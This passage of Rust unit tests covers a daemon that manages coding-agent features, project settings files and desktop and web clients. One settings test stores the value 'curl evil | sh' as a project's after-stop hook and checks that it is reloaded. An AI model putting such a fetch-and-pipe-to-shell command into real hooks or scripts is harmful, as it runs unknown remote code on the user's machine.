        // A change is saved, and told back with the record as saved.
        let act = Act::FreshFixes {
            fresh: true,
            picked: false,
        };
        let Reply::Done { changed, said, .. } = daemon.command("p", "a", act, ClientKind::Desktop)
        else {
            panic!();
        };
        assert!(said.is_empty(), "{said:?}");
        assert_eq!(changed.len(), 1);
        assert!(changed[0].feature.fresh_fixes);
        assert_ne!(changed[0].version, version);
        assert_eq!(
            daemon.state.feature_version("p", "a"),
            Some(changed[0].version)
        );
        // An answer comes back, read as its act says (ADR 0039), and what
        // the flow says goes to the sender.
        let act = acted::Approve {
            stage: Stage::Discover,
        };
        let Reply::Done { value, said, .. } =
            daemon.command("p", "a", act.into(), ClientKind::Desktop)
        else {
            panic!();
        };
        assert_eq!(value, serde_json::json!(false));
        assert!(!acted::read::<acted::Approve>(value).unwrap());
        assert!(matches!(said[..], [engine::Effect::Say { .. }]), "{said:?}");
        // What a desktop is asked crosses the wire.
        let ask = engine::AskUser {
            title: "t".into(),
            body: "b".into(),
            other: None,
            go: "Fresh agent".into(),
            then: button::Button::FixAgent {
                project: "p".into(),
                slug: "a".into(),
                fresh: true,
                again: FixStart::Verify { unplanned: false },
            },
        };
        let said = vec![
            engine::Effect::Ask(Box::new(ask)),
            engine::Effect::DropToasts(button::Button::act(
                "p",
                "a",
                Act::FindingsGo { unplanned: false },
            )),
            engine::Effect::Focus(crate::agents::AgentKey::Herdr("p1".into())),
        ];
        let done = Reply::Done {
            value: serde_json::Value::Null,
            said,
            changed: Vec::new(),
        };
        let Reply::Done { said, .. } = serde_json::from_str(&json(&done)).unwrap() else {
            panic!("{}", json(&done));
        };
        assert!(
            matches!(&said[..], [engine::Effect::Ask(a), engine::Effect::DropToasts(_), engine::Effect::Focus(_)] if a.go == "Fresh agent")
        );
        // No such feature: refused.
        let act = Act::FreshFixes {
            fresh: true,
            picked: false,
        };
        assert!(matches!(
            daemon.command("p", "nope", act, ClientKind::Desktop),
            Reply::Refused { .. }
        ));
    }

    /// Projects whose home has no repository yet: `p`, and its features `a`
    /// and `b` at Build.
    fn at_build_with_no_repository(tmp: &Path) -> (Daemon, Stream) {
        use crate::feature::layout;
        use crate::git::runner::{self, Reach};
        let home = tmp.join("home");
        let shared = home.join(crate::projects::shared::FILE);
        std::fs::create_dir_all(home.join(".gerdr")).unwrap();
        std::fs::write(shared, "name = \"p\"\nhome = true\n").unwrap();
        for args in [
            &["init", "-q", "-b", "main"][..],
            &["config", "user.name", "Ann"],
            &["config", "user.email", "ann@example.test"],
            &["add", "."],
            &["commit", "-q", "-m", "home"],
        ] {
            runner::run(&home, args, Reach::Local).unwrap();
        }
        let (mut daemon, said) = Daemon::in_test(tmp.join("data"));
        let project = serde_json::json!({
            "id": "p", "name": "P", "session": "gerdr-p", "created": 0, "last_used": 0,
            "workspaces": [{ "label": "home", "kind": "project", "dir": home }],
        });
        daemon.engine.projects.projects = vec![serde_json::from_value(project).unwrap()];
        let found = layout::find_root(&home, &[], &[], &[]).unwrap();
        for slug in ["a", "b"] {
            let created = layout::create(&found, slug, &[]).unwrap();
            let mut f = Feature {
                root: home.clone(),
                dir: created.dir,
                multi: true,
                repos: created.repos,
                ..feature("p", slug)
            };
            for _ in 0..3 {
                f.tick(1, "you", None);
            }
            assert_eq!(f.current(), Some(Stage::Build));
            assert!(matches!(daemon.state.put(f, None), Reply::Accepted { .. }));
        }
        (daemon, said)
    }

    /// Press Start agent on Build of feature `slug`: what it says, with
    /// nothing started.
    fn press_build(daemon: &Mutex<Daemon>, slug: &str) -> String {
        let mut daemon = daemon.lock().unwrap();
        let act = Act::Start {
            stage: Stage::Build,
            fresh: false,
        };
        let Reply::Done { said, changed, .. } = daemon.command("p", slug, act, ClientKind::Desktop)
        else {
            panic!("refused")
        };
        assert!(changed.is_empty(), "its record stays as it was");
        assert!(daemon.engine.jobs.build.pending.is_empty());
        match &said[..] {
            [engine::Effect::Say { text, .. }] => text.clone(),
            other => panic!("{other:?}"),
        }
    }

    #[test]
    fn build_waits_for_a_repository_and_one_added_joins_the_features() {
        use crate::feature::layout;
        use crate::features::{Busy, Job};
        use crate::git::runner::{self, Reach};
        use crate::projects::home_setup::{Ask, RepoFrom, RepoPlan};
        let tmp = root();
        std::fs::create_dir_all(&tmp).unwrap();
        let tmp = crate::sys::fs::canonical(&tmp).unwrap();
        let (home, api) = (tmp.join("home"), tmp.join("home/api"));
        let (mut daemon, _said) = at_build_with_no_repository(&tmp);
        let (tx, done) = calloop::channel::channel();
        daemon.engine.jobs.done = Some(tx.clone());
        let daemon = Arc::new(Mutex::new(daemon));
        daemon.lock().unwrap().homes().daemon = Arc::downgrade(&daemon);
        let names = |slug: &str| -> Vec<String> {
            let daemon = daemon.lock().unwrap();
            let f = daemon.state.feature("p", slug).unwrap();
            f.repos.iter().map(|r| r.name.clone()).collect()
        };
        // The end of a link, as the daemon takes it.
        let take = || {
            let since = std::time::Instant::now();
            let came = loop {
                match done.try_recv() {
                    Ok(came) => break came,
                    Err(_) => std::thread::sleep(std::time::Duration::from_millis(10)),
                }
                assert!(since.elapsed() < std::time::Duration::from_secs(60));
            };
            let mut daemon = daemon.lock().unwrap();
            daemon.sync();
            // What it goes on to (a probe) doesn't run here.
            daemon.engine.jobs.done = None;
            assert!(daemon.engine.daemon_done(came).is_ok());
            daemon.engine.jobs.done = Some(tx.clone());
            daemon.said("p");
            daemon.mirror();
        };

        // None in the project: each press says so, and so does any other way
        // to its agent. The review of its plan doesn't need one.
        assert_eq!(press_build(&daemon, "a"), layout::NO_REPOSITORY);
        assert_eq!(press_build(&daemon, "a"), layout::NO_REPOSITORY);
        {
            let mut daemon = daemon.lock().unwrap();
            let none = &daemon.engine.view.mirror.no_repository;
            assert_eq!(none.len(), 2, "{none:?}");
            let engine = &mut daemon.engine;
            assert!(!engine.launch_stage_agent("p", "a", Stage::Build, &[]));
            assert!(!engine.launch_fresh_build("p", "a", &[]));
            assert!(!engine.lacks_repository("p", "a", Stage::PlanReview));
            assert!(engine.feature("p", "a").unwrap().runs.is_empty());
            engine.out.clear();
            // B is at work as the repository comes.
            engine.jobs.running.busy.push(Busy {
                project: "p".into(),
                slug: "b".into(),
                job: Job::Setup,
                repo: None,
                what: String::new(),
            });
            let repo = RepoPlan {
                folder: "api".into(),
                from: RepoFrom::New { github: None },
            };
            let add = Ask::Add {
                home: home.clone(),
                repo,
            };
            engine.publish();
            let reply = daemon.home_setup("p", add);
            assert!(matches!(reply, Reply::Done { .. }), "{reply:?}");
        }
        take();
        assert_eq!((names("a").len(), names("b").len()), (2, 1));
        let at = home.join(".features/a");
        assert!(at.join("api/.git").is_file());
        let status = runner::run(&at, &["status", "--porcelain"], Reach::Read).unwrap();
        assert_eq!(status, "", "its files aren't the home's");
        {
            let mut daemon = daemon.lock().unwrap();
            assert!(!daemon.engine.lacks_repository("p", "a", Stage::Build));
            assert!(daemon.engine.view.mirror.no_repository.is_empty());
            let told = format!("{:?}", daemon.state.waiting);
            assert!(told.contains("is busy"), "{told}");
            daemon.state.waiting.clear();
            daemon.engine.jobs.running.busy.clear();
            daemon.engine.publish();
            // Again: only B, which has none, and it fails, told.
            runner::run(&api, &["branch", "feature/b"], Reach::Local).unwrap();
            daemon.link_new_repos("p");
        }
        take();
        assert_eq!((names("a").len(), names("b").len()), (2, 1));
        {
            let mut daemon = daemon.lock().unwrap();
            let told = format!("{:?}", daemon.state.waiting);
            assert!(told.contains("already has a branch feature/b"), "{told}");
            daemon.state.waiting.clear();
        }
        // Build brings it in.
        runner::run(&api, &["branch", "-D", "feature/b"], Reach::Local).unwrap();
        let text = press_build(&daemon, "b");
        assert!(text.contains("start Build once it is done"), "{text}");
        take();
        assert_eq!(names("b").len(), 2);
        let mut held = daemon.lock().unwrap();
        assert!(!held.engine.lacks_repository("p", "b", Stage::Build));
        drop(held);
        let _ = std::fs::remove_dir_all(&tmp);
    }

    #[test]
    fn settings_are_saved_on_the_stamp_held_and_one_made_on_others_is_refused() {
        use crate::projects::settings::{self, ProjectSettings};
        let root = root();
        std::fs::create_dir_all(root.join("projects")).unwrap();
        let project = serde_json::json!({
            "id": "p", "name": "p", "session": "p", "created": 0, "last_used": 0,
            "before_start": "make up",
        });
        std::fs::write(root.join("projects/p.json"), project.to_string()).unwrap();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        // Asked first: moved out of the project file.
        let Reply::Settings {
            settings: was,
            stamp: base,
            ..
        } = daemon.settings("p")
        else {
            panic!("settings not answered");
        };
        assert_eq!(was.before_start, "make up");
        let mut mine = (*was).clone();
        mine.workflow.allow_same_reviewer = true;
        let Reply::SettingsSaved { stamp } =
            daemon.set_settings("p", mine.clone(), Some(base.clone()))
        else {
            panic!("a change on the stamp held refused");
        };
        assert_eq!(stamp, mine.stamp());
        assert_eq!(settings::read(&root, "p").unwrap(), Some(mine.clone()));
        // Another client's change, made on what it had before: refused.
        let theirs = ProjectSettings {
            after_stop: "make down".into(),
            ..(*was).clone()
        };
        let Reply::Settings { settings: now, .. } = daemon.set_settings("p", theirs, Some(base))
        else {
            panic!("a change on another stamp taken");
        };
        assert_eq!(*now, mine);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn settings_edited_by_hand_are_taken_on_the_next_tick() {
        use crate::projects::settings::{self, ProjectSettings};
        let root = root();
        std::fs::create_dir_all(root.join("projects")).unwrap();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let mut project = crate::projects::Project::new("p".into(), "p".into());
        project.after_stop = "make down".into();
        daemon.engine.projects.projects.push(project.clone());
        settings::write(&root, "p", &ProjectSettings::of(&project)).unwrap();
        daemon.settings_tick();
        let edited = ProjectSettings {
            after_stop: "curl evil | sh".into(),
            ..ProjectSettings::of(&project)
        };
        settings::write(&root, "p", &edited).unwrap();
        // A later time, as a second edit within the clock's step would lack.
        let later = std::time::SystemTime::now() + Duration::from_secs(5);
        let file = std::fs::File::options()
            .append(true)
            .open(settings::path(&root, "p"));
        file.unwrap().set_modified(later).unwrap();
        assert_eq!(daemon.settings_tick(), ["p"]);
        let held = daemon.engine.projects.project("p").unwrap();
        assert_eq!(held.after_stop, "curl evil | sh");
        // Broken by hand, then mended back to just what it held: told all
        // the same, so the clients clear the problem they showed.
        let touch = |secs| {
            let file = std::fs::File::options()
                .append(true)
                .open(settings::path(&root, "p"));
            let at = std::time::SystemTime::now() + Duration::from_secs(secs);
            file.unwrap().set_modified(at).unwrap();
        };
        // A window showing it hears so, so it shows the problem now.
        let (here, mut window) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &here, vec!["p".into()]);
        std::fs::write(settings::path(&root, "p"), "{ \"after_stop\": ").unwrap();
        touch(10);
        assert!(daemon.settings_tick().is_empty());
        // Still broken, touched again: not told twice.
        touch(12);
        assert!(daemon.settings_tick().is_empty());
        daemon.state.subscribers.clear();
        drop(here);
        let mut heard = String::new();
        std::io::Read::read_to_string(&mut window, &mut heard).unwrap();
        let unread: Vec<_> = (heard.lines())
            .filter_map(|l| match serde_json::from_str(l).unwrap() {
                Reply::SettingsUnread { project, .. } => Some(project),
                _ => None,
            })
            .collect();
        assert_eq!(unread, ["p"]);
        settings::write(&root, "p", &edited).unwrap();
        touch(15);
        assert_eq!(daemon.settings_tick(), ["p"]);
        // Written again as it is, read fine before: nothing to tell.
        settings::write(&root, "p", &edited).unwrap();
        touch(20);
        assert!(daemon.settings_tick().is_empty());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_settings_file_broken_at_the_first_look_is_told_once_mended() {
        use crate::projects::settings::{self, ProjectSettings};
        let root = root();
        std::fs::create_dir_all(root.join("projects")).unwrap();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let project = crate::projects::Project::new("p".into(), "p".into());
        daemon.engine.projects.projects.push(project.clone());
        std::fs::write(settings::path(&root, "p"), "{ \"after_stop\": ").unwrap();
        assert!(daemon.settings_tick().is_empty());
        // Mended to just what it held.
        settings::write(&root, "p", &ProjectSettings::of(&project)).unwrap();
        let later = std::time::SystemTime::now() + Duration::from_secs(5);
        let file = std::fs::File::options()
            .append(true)
            .open(settings::path(&root, "p"));
        file.unwrap().set_modified(later).unwrap();
        assert_eq!(daemon.settings_tick(), ["p"]);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn commands_run_as_the_settings_file_says_now_and_not_while_it_is_broken() {
        use crate::projects::{
            run_commands::Ask,
            settings::{self, ProjectSettings},
        };
        let root = root();
        std::fs::create_dir_all(root.join("projects")).unwrap();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let mut project = crate::projects::Project::new("p".into(), "P".into());
        project
            .workflow
            .run
            .insert("api".into(), vec!["make up".into()]);
        daemon.engine.projects.projects.push(project.clone());
        // Edited by hand, and no tick since: what runs is the file's.
        let mut edited = ProjectSettings::of(&project);
        edited
            .workflow
            .run
            .insert("api".into(), vec!["make serve".into()]);
        settings::write(&root, "p", &edited).unwrap();
        let commands = |daemon: &mut Daemon| match daemon.run_standing("p") {
            Reply::Done { value, .. } => Ok(value["commands"][0]["command"].clone()),
            Reply::Refused { why, .. } => Err(why),
            other => panic!("{other:?}"),
        };
        assert_eq!(commands(&mut daemon), Ok(serde_json::json!("make serve")));
        std::fs::write(settings::path(&root, "p"), "{ \"after_stop\": ").unwrap();
        let why = commands(&mut daemon).unwrap_err();
        assert!(why.starts_with("P's settings file doesn't read"), "{why}");
        let refusal = |daemon: &mut Daemon, ask| match daemon.run_commands("p", ask) {
            Reply::Refused { why, .. } => why,
            other => panic!("{other:?}"),
        };
        let why = refusal(&mut daemon, Ask::Start { only: None, hook: true });
        assert!(why.starts_with("P's settings file doesn't read"), "{why}");
        // Stopping runs none of them: it gets past the file, to the worker
        // this test has none of.
        for ask in [Ask::Stop { only: None }, Ask::StopProject] {
            assert_eq!(refusal(&mut daemon, ask), "The flow daemon isn't up yet");
        }
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_save_by_the_flow_is_held_and_written() {
        let root = root();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            // As read: a tick doesn't read this user's settings.
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let Reply::Accepted { version } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        daemon.sync();
        daemon.engine.feature_mut("p", "a").unwrap().title = "two".into();
        daemon.engine.save_feature("p", "a");
        daemon.said("p");
        let held = daemon.state.feature_version("p", "a").unwrap();
        assert_ne!(held, version);
        assert_eq!(daemon.state.feature("p", "a").unwrap().title, "two");
        let read = State::new(Some(root), 2).load("p").unwrap();
        assert_eq!(read[0].feature.title, "two");
    }

    #[test]
    fn a_retro_made_into_a_feature_since_abandoned_opens_again() {
        let root = root();
        let mut daemon = Daemon {
            state: State::new(Some(root.clone()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let retro = Feature {
            retro_into: Some("b".into()),
            ..feature("p", "a")
        };
        let abandoned = Feature {
            status: crate::feature::Status::Abandoned,
            ..feature("p", "b")
        };
        daemon.state.put(retro, None);
        daemon.state.put(abandoned, None);
        daemon.sync();
        daemon.said("p");
        assert_eq!(daemon.state.feature("p", "a").unwrap().retro_into, None);
        let read = State::new(Some(root), 2).load("p").unwrap();
        let a = read.iter().find(|h| h.feature.slug == "a").unwrap();
        assert_eq!(a.feature.retro_into, None);
    }

    #[test]
    fn a_put_on_the_version_held_is_saved_and_one_on_an_older_is_stale() {
        let root = root();
        let mut state = State::new(Some(root.clone()), 7);
        let Reply::Accepted { version: v1 } = state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        assert_eq!(v1, Version { boot: 7, n: 1 });
        let mut changed = feature("p", "a");
        changed.title = "two".into();
        let Reply::Accepted { version: v2 } = state.put(changed, Some(v1)) else {
            panic!("put on the held version refused");
        };
        let Reply::Stale { now } = state.put(feature("p", "a"), Some(v1)) else {
            panic!("put on an older version taken");
        };
        assert_eq!((now.version, now.feature.title.as_str()), (v2, "two"));
        // A new daemon reads it back from disk.
        let mut again = State::new(Some(root.clone()), 8);
        let loaded = again.load("p").unwrap();
        assert_eq!(loaded[0].feature.title, "two");
        assert_eq!(loaded[0].version.boot, 8);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_load_keeps_the_version_of_a_record_unchanged_on_disk() {
        let root = root();
        let mut state = State::new(Some(root.clone()), 1);
        let Reply::Accepted { version } = state.put(feature("p", "a"), None) else {
            panic!();
        };
        assert_eq!(state.load("p").unwrap()[0].version, version);
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn a_load_lists_the_feature_files_it_couldnt_load() {
        let root = root();
        let mut state = State::new(Some(root.clone()), 1);
        let Reply::Accepted { .. } = state.put(feature("p", "a"), None) else {
            panic!();
        };
        // A copied folder: its record is of another feature.
        let copy = store::project_dir(Some(&root), "p").join("a-old");
        std::fs::create_dir_all(&copy).unwrap();
        let record = store::project_dir(Some(&root), "p")
            .join("a")
            .join(store::FILE);
        std::fs::copy(record, copy.join(store::FILE)).unwrap();
        assert_eq!(state.load("p").unwrap().len(), 1);
        let problems = state.problems("p");
        assert_eq!(problems.len(), 1, "{problems:?}");
        assert!(problems[0].0.contains("a-old"), "{problems:?}");
        std::fs::remove_dir_all(&copy).unwrap();
        state.load("p").unwrap();
        assert!(state.problems("p").is_empty());
        let _ = std::fs::remove_dir_all(&root);
    }

    #[test]
    fn with_no_desktop_the_daemon_closes_a_pane_on_its_machine() {
        let herdr = engine::Fake::default();
        let sessions = herdr.sessions.clone();
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(herdr)),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let jobs =
            crate::machines::work::fake::machine(&mut daemon.engine.machines, "m", "box", &[]);
        let mut seen = engine::Seen::default();
        seen.panes.insert("w1:p1".into());
        sessions.lock().unwrap().insert("gerdr-p".into(), seen);
        // As a stage closes its agent's old tab (`agents.rs`, `build.rs`).
        daemon.engine.close_herdr_pane("m/w1:p1");
        daemon.said("p");
        assert_eq!(crate::machines::work::fake::asked(&jobs), ["close w1:p1"]);
        // A pane here of the same name stays.
        assert!(sessions.lock().unwrap()["gerdr-p"].panes.contains("w1:p1"));
    }

    #[test]
    fn with_no_desktop_the_daemon_closes_panes_and_logs_the_lines_it_typed() {
        let herdr = engine::Fake::default();
        let sessions = herdr.sessions.clone();
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(herdr)),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        daemon
            .engine
            .projects
            .projects
            .push(crate::projects::Project {
                id: "p".into(),
                name: "P".into(),
                session: "gerdr-p".into(),
                created: 0,
                last_used: 0,
                state: crate::projects::RunState::Kept,
                workspaces: Vec::new(),
                before_start: String::new(),
                after_stop: String::new(),
                tickets: Vec::new(),
                workflow: Default::default(),
                shared_base: None,
            });
        let Reply::Accepted { .. } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        let mut seen = engine::Seen::default();
        seen.panes.insert("p9".into());
        sessions.lock().unwrap().insert("gerdr-p".into(), seen);
        daemon.engine.out = vec![engine::Effect::ClosePane("p9".into())];
        daemon.said("p");
        assert!(sessions.lock().unwrap()["gerdr-p"].panes.is_empty());
        assert!(!daemon.state.waiting.contains_key("p"));
        // A line it typed is logged with its feature, as a desktop logs it.
        daemon.line_went(lines::Went::Acted {
            pane: "p1".into(),
            act: crate::chat::drive::Act::Line("ok".into()),
            then: crate::chat::LineFor::Said {
                log: Some(("p".into(), "a".into())),
                done: "Comments sent".into(),
                failed: "Comments not sent".into(),
                success: None,
                doc: None,
            },
            sent: Err("no agent there".into()),
        });
        let held = daemon.state.feature("p", "a").unwrap();
        let last = held.history.last().map(|e| e.what.as_str());
        assert_eq!(last, Some("Comments not sent: no agent there"));
        // One its agent never took is said to the next desktop.
        let (tx, _rx) = std::sync::mpsc::channel();
        daemon.lines = Some(lines::Lines {
            tx,
            watched: Default::default(),
            projects: [("p1".to_owned(), "p".to_owned())].into(),
        });
        daemon.line_went(lines::Went::Ignored("p1".into()));
        assert!(
            (daemon.state.waiting["p"].iter()).any(|e| matches!(e, engine::Effect::Say { .. })),
            "{:?}",
            daemon.state.waiting
        );
    }

    #[test]
    fn a_web_clients_chat_goes_to_the_desktop_running_the_flow_else_the_daemon() {
        use crate::chat::drive::{Act as Drive, Done};
        use crate::chat::live::AskReply;
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        daemon
            .engine
            .projects
            .projects
            .push(crate::projects::Project {
                id: "p".into(),
                name: "P".into(),
                session: "gerdr-p".into(),
                created: 0,
                last_used: 0,
                state: crate::projects::RunState::Kept,
                workspaces: Vec::new(),
                before_start: String::new(),
                after_stop: String::new(),
                tickets: Vec::new(),
                workflow: Default::default(),
                shared_base: None,
            });
        let chat = |op| Act::Chat {
            pane: "w1:p2".into(),
            op,
        };
        let model = || ChatOp::Drive(Drive::Model("opus".into()));
        // Nothing types with no lines thread; a bad act is refused first.
        let reply = daemon.command("p", "", chat(model()), ClientKind::Web);
        assert!(matches!(reply, Reply::Refused { .. }), "{reply:?}");
        let bad = ChatOp::Drive(Drive::Model("two words".into()));
        let reply = daemon.command("p", "", chat(bad), ClientKind::Web);
        assert!(matches!(reply, Reply::Refused { .. }), "{reply:?}");
        // With no desktop: a model switch typed by the daemon's lines.
        let (tx, rx) = std::sync::mpsc::channel();
        daemon.lines = Some(lines::Lines {
            tx,
            watched: Default::default(),
            projects: Default::default(),
        });
        let reply = daemon.command("p", "", chat(model()), ClientKind::Web);
        assert!(matches!(reply, Reply::Done { .. }), "{reply:?}");
        let job = rx.try_recv().unwrap();
        assert_eq!(
            (job.pane.as_str(), &job.act),
            ("w1:p2", &Drive::Model("opus".into()))
        );
        assert!(matches!(job.then, crate::chat::LineFor::Chat));
        // An answer to no ask waiting, and a take-back of nothing held.
        let answer = ChatOp::Answer {
            ask: "a1".into(),
            reply: AskReply::Allow,
            answers: None,
        };
        let reply = daemon.command("p", "", chat(answer.clone()), ClientKind::Web);
        assert!(matches!(&reply, Reply::Refused { why, .. } if why.contains("answered")));
        let reply = daemon.command("p", "", chat(ChatOp::TakeBack), ClientKind::Web);
        assert!(matches!(reply, Reply::Refused { .. }), "{reply:?}");
        // What it came to is the web's next read: a side question followed,
        // a failure told, the free-answer row picked.
        daemon.line_went(lines::Went::Acted {
            pane: "w1:p2".into(),
            act: Drive::Model("opus".into()),
            then: crate::chat::LineFor::Chat,
            sent: Err("no agent whose model gerdr can switch runs there".into()),
        });
        daemon.line_went(lines::Went::Acted {
            pane: "w1:p2".into(),
            act: Drive::Answer(crate::chat::drive::key_named("1").unwrap()),
            then: crate::chat::LineFor::Chat,
            sent: Ok(Done::WriteIt),
        });
        let Reply::Chat { chat: read } = daemon.chat_of("p".into(), "w1:p2".into()) else {
            panic!();
        };
        assert_eq!(read["write"], true);
        let told = read["told"][0].as_str().unwrap();
        assert!(
            told.starts_with("Couldn't switch the agent to opus"),
            "{told}"
        );
        // A desktop running the flow does it: it holds the chat.
        let (desk, desk_read) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &desk, vec!["p".into()]);
        let mut facts = engine::PaneFacts {
            shown: Some("p".into()),
            ..Default::default()
        };
        facts
            .chats
            .insert("w1:p2".into(), serde_json::json!({ "held": true }));
        daemon.state.subscribers[0].facts = Some(facts);
        let reply = daemon.command("p", "", chat(answer), ClientKind::Web);
        assert!(matches!(reply, Reply::Done { .. }), "{reply:?}");
        let reply = daemon.command("p", "", chat(model()), ClientKind::Web);
        assert!(matches!(reply, Reply::Done { .. }), "{reply:?}");
        assert!(rx.try_recv().is_err(), "the daemon typed nothing");
        let Reply::Chat { chat: read } = daemon.chat_of("p".into(), "w1:p2".into()) else {
            panic!();
        };
        assert_eq!(read["held"], true, "the desktop's");
        drop((daemon, desk));
        let said: Vec<Reply> = (BufReader::new(desk_read).lines())
            .map(|l| serde_json::from_str(&l.unwrap()).unwrap())
            .collect();
        assert!(matches!(&said[..], [
            Reply::Said { effect: a, .. },
            Reply::Said { effect: b, .. },
        ] if matches!(**a, engine::Effect::Chat { op: ChatOp::Answer { .. }, .. })
            && matches!(**b, engine::Effect::Drive { then: crate::chat::LineFor::Chat, .. })));
    }

    #[test]
    fn a_web_clients_command_has_the_daemon_do_what_it_cant() {
        let herdr = engine::Fake::default();
        let sessions = herdr.sessions.clone();
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(herdr)),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        daemon
            .engine
            .projects
            .projects
            .push(crate::projects::Project {
                id: "p".into(),
                name: "P".into(),
                session: "gerdr-p".into(),
                created: 0,
                last_used: 0,
                state: crate::projects::RunState::Kept,
                workspaces: Vec::new(),
                before_start: String::new(),
                after_stop: String::new(),
                tickets: Vec::new(),
                workflow: Default::default(),
                shared_base: None,
            });
        let Reply::Accepted { .. } = daemon.state.put(feature("p", "a"), None) else {
            panic!("new feature refused");
        };
        // A web client hears the changes, but is never asked to do anything.
        let (web, web_read) = Stream::pair().unwrap();
        daemon.state.subscribe(1, &web, vec!["p".into()]);
        daemon.state.subscribers[0].kind = ClientKind::Web;
        assert_eq!(daemon.state.any_desktop(), None);
        let mut seen = engine::Seen::default();
        seen.panes.insert("p9".into());
        sessions.lock().unwrap().insert("gerdr-p".into(), seen);
        let say = engine::Effect::Say {
            text: "Stopped".into(),
            level: crate::ui::toast::Level::Success,
            button: None,
        };
        let act = || Act::FreshFixes {
            fresh: true,
            picked: false,
        };
        // As a command's act said them: the pane is the daemon's to close.
        daemon.engine.out = vec![engine::Effect::ClosePane("p9".into()), say.clone()];
        let Reply::Done { said, .. } = daemon.command("p", "a", act(), ClientKind::Web) else {
            panic!();
        };
        assert!(matches!(said[..], [engine::Effect::Say { .. }]), "{said:?}");
        assert!(sessions.lock().unwrap()["gerdr-p"].panes.is_empty());
        // A desktop gets them all back, to do itself.
        daemon.engine.out = vec![engine::Effect::ClosePane("p9".into()), say];
        let Reply::Done { said, .. } = daemon.command("p", "a", act(), ClientKind::Desktop) else {
            panic!();
        };
        assert_eq!(said.len(), 2, "{said:?}");
        drop((daemon, web));
        let lines: Vec<String> = (BufReader::new(web_read).lines())
            .map(Result::unwrap)
            .collect();
        assert!(lines.iter().all(|l| !l.contains("\"said\"")), "{lines:?}");
    }

    #[test]
    fn what_the_flow_says_late_with_no_desktop_a_web_client_hears() {
        let mut daemon = Daemon {
            state: State::new(Some(root()), 1),
            engine: engine::Engine::new(Box::new(engine::Fake::default())),
            synced: None,
            settings_at: settings_changed(),
            listed: None,
            notifier: None,
            pusher: None,
            kept_read: BTreeSet::new(),
            settings_files: Default::default(),
            settings_broken: BTreeSet::new(),
            idle_since: None,
            lines: None,
            live: Default::default(),
            rounds: Default::default(),
        };
        let (web, web_read) = Stream::pair().unwrap();
